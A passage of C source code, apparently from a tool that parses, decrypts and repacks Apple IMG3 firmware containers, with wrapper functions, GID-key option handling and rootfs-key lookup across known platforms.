    for (int i = 0; !found && asr_platforms[i]; i++)
      found = rootfs_key_try(&rd, &fs, asr_platforms[i]);
  }
  if (found)
    goto out;
  if (rd.n < 0x402 || memcmp(rd.p + 0x400, "H+", 2))
    fail("could not resolve the rootfs key: the ramdisk has no HFS+ header, "
         "check that it is decrypted");
  else if (platform)
    fail("could not resolve the rootfs key: wrong platform");
  else
    fail("could not resolve the rootfs key: no known platform matches (try "
         "--platform)");
out:
  free(input.p);
  free(rd.p);
  return !found;
}

int container_magic(const char *path) {
  unsigned char magic[4];
  FILE *f = fopen(path, "rb");
  if (!f)
    return -1;
  size_t count = fread(magic, 1, sizeof(magic), f);
  fclose(f);
  return is_container(magic, count);
}

int container_is(const unsigned char *p, size_t n) { return is_container(p, n); }

int container_parse(const Blob *b, Image *m) { return parse(b, m); }

int container_parse_lenient(const Blob *b, Image *m) {
  if (b->n < 4 || memcmp(b->p, "3gmI", 4))
    return fail("not an IMG3 file");
  return parse_image(b, m, 1);
}

int container_decode(const Blob *b, const Image *m, Img3Options *options,
                     int decompress, Blob *out) {
  return decode(b, m, options, decompress, out);
}

int container_repack(const Blob *b, const Image *m, const Blob *raw,
                     const char *path, const char *key, const char *iv) {
  return replace(b, m, raw, path, key, iv);
}

int container_gid(const char *option, Gid *gid) {
  if (!strcmp(option, "--pseudo-gid"))
    *gid = pseudo_gid;
  else if (!strcmp(option, "--8930-gid"))
    *gid = s5l8930_gid;
  else
    return 1;
  return 0;
}

int container_parse_ivkey(const char *key, const char *iv,
                          unsigned char ivkey[48], size_t *key_size) {
  return parse_ivkey(key, iv, ivkey, key_size);
}
